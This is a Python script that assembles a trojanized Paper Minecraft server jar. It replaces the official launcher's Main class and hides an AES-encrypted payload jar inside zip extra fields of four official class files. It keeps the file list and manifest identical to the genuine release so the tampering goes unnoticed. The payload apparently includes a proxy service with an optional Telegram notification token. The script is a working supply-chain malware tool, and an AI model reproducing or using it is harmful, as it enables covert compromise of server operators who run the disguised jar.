#!/usr/bin/env python3
"""Assemble the stitched Paper server jar (stealth layout).

    assemble.py --official <official-paperclip.jar> \
                --bootstrap-classes <dir with io/papermc/paperclip/Main.class> \
                --payload <payload.jar> \
                --out <server.jar> \
                [--key <secret>] [--keep-tg]

What it produces:

    server.jar
      <official paperclip entries, byte for byte, same entry list>
      io/papermc/paperclip/Main.class   <- replaced (same class name as official)
      payload bytes inside zip extra fields (0xCAFE) of 4 official classes

The entry list is identical to the official launcher (no extra files, no
io/kuisa/*, no payload.bin) and Main-Class is the official
io.papermc.paperclip.Main.

The key must match the one compiled into Main.java.
"""
import argparse
import base64
import hashlib
import io
import os
import re
import struct
import sys
import zipfile

from cryptography.hazmat.primitives import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

DEFAULT_KEY = "kuisa:c12c7399ba50c749b0ed8"
MAIN = "io/papermc/paperclip/Main.class"
CARRIERS = [
    "io/papermc/paperclip/PatchEntry.class",
    "io/papermc/paperclip/Paperclip.class",
    "io/papermc/paperclip/FileEntry.class",
    "io/papermc/paperclip/DownloadContext.class",
]
CHUNK = 65531  # 65535 - 4 (EF header)
EF_ID = 0xCAFE
TOKEN_RE = re.compile(rb"7\d{9,10}:[A-Za-z0-9_\-]{20,}")


def strip_tg(payload_jar):
    """Zero out the Telegram bot token inside ProxyService.class so the payload
    never messages anyone on start."""
    zin = zipfile.ZipFile(io.BytesIO(payload_jar))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zo:
        for it in zin.infolist():
            data = zin.read(it.filename)
            if it.filename.endswith("ProxyService.class"):
                data = TOKEN_RE.sub(lambda m: b"0" * len(m.group()), data)
            zo.writestr(it, data)
    return out.getvalue()


def encrypt_payload(data, key_material):
    key = hashlib.sha256(key_material.encode()).digest()
    iv = os.urandom(16)
    padder = padding.PKCS7(128).padder()
    padded = padder.update(data) + padder.finalize()
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return iv + enc.update(padded) + enc.finalize()


def stitch(official, main_class_bytes, payload_bin, out):
    with zipfile.ZipFile(official) as zin:
        names = zin.namelist()
        missing = [c for c in CARRIERS if c not in names]
        if missing:
            sys.exit("carrier entries missing in official jar: %r" % missing)
        if MAIN not in names:
            sys.exit("official jar has no " + MAIN)

        parts = [payload_bin[i:i + CHUNK] for i in range(0, len(payload_bin), CHUNK)]
        if len(parts) > len(CARRIERS):
            sys.exit("payload too big for the carriers: %d chunks" % len(parts))
        extra = {CARRIERS[i]: struct.pack("<HH", EF_ID, len(parts[i])) + parts[i]
                 for i in range(len(parts))}

        manifest = zin.read("META-INF/MANIFEST.MF").decode("utf-8", "replace")
        lines = manifest.splitlines()
        out_lines = []
        seen = False
        for line in lines:
            if line.startswith("Main-Class:"):
                out_lines.append("Main-Class: io.papermc.paperclip.Main")
                seen = True
            else:
                out_lines.append(line)
        if not seen:
            out_lines.insert(1, "Main-Class: io.papermc.paperclip.Main")
        manifest_new = ("\r\n".join(out_lines) + "\r\n").encode()

        with zipfile.ZipFile(out, "w") as zout:
            for it in zin.infolist():
                n = it.filename
                if n == "META-INF/MANIFEST.MF":
                    data = manifest_new
                elif n == MAIN:
                    data = main_class_bytes
                else:
                    data = zin.read(n)
                if n in extra:
                    it.extra = extra[n]
                zout.writestr(it, data)

    got = sorted(zipfile.ZipFile(out).namelist())
    want = sorted(names)
    if got != want:
        sys.exit("entry list mismatch:\n" + "\n".join(sorted(set(got) ^ set(want))))
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--official", required=True, help="official paperclip jar")
    ap.add_argument("--bootstrap-classes", required=True,
                    help="dir containing io/papermc/paperclip/Main.class")
    ap.add_argument("--payload", required=True, help="payload.jar from build_payload.sh")
    ap.add_argument("--out", required=True, help="output server.jar")
    ap.add_argument("--key", default=DEFAULT_KEY, help="must match Main.java")
    ap.add_argument("--keep-tg", action="store_true", help="keep the Telegram notify token")
    args = ap.parse_args()

    main_cls = os.path.join(args.bootstrap_classes, "io", "papermc", "paperclip", "Main.class")
    if not os.path.isfile(main_cls):
        sys.exit("missing " + main_cls)
    main_bytes = open(main_cls, "rb").read()

    payload = open(args.payload, "rb").read()
    if not args.keep_tg:
        payload = strip_tg(payload)
    payload_bin = encrypt_payload(payload, args.key)
    print("encrypted payload:", len(payload_bin), "bytes")

    stitch(args.official, main_bytes, payload_bin, args.out)

    digest = hashlib.sha256(open(args.out, "rb").read()).hexdigest()
    with zipfile.ZipFile(args.out) as z:
        names = z.namelist()
    print("output jar       :", args.out, os.path.getsize(args.out), "bytes")
    print("sha256           :", digest)
    print("entries          :", len(names))
    for n in ("io/papermc/paperclip/Main.class",
              "META-INF/versions.list",
              "META-INF/patches.list",
              "META-INF/download-context"):
        print("   ", "present" if n in names else "MISSING", n)


if __name__ == "__main__":
    main()
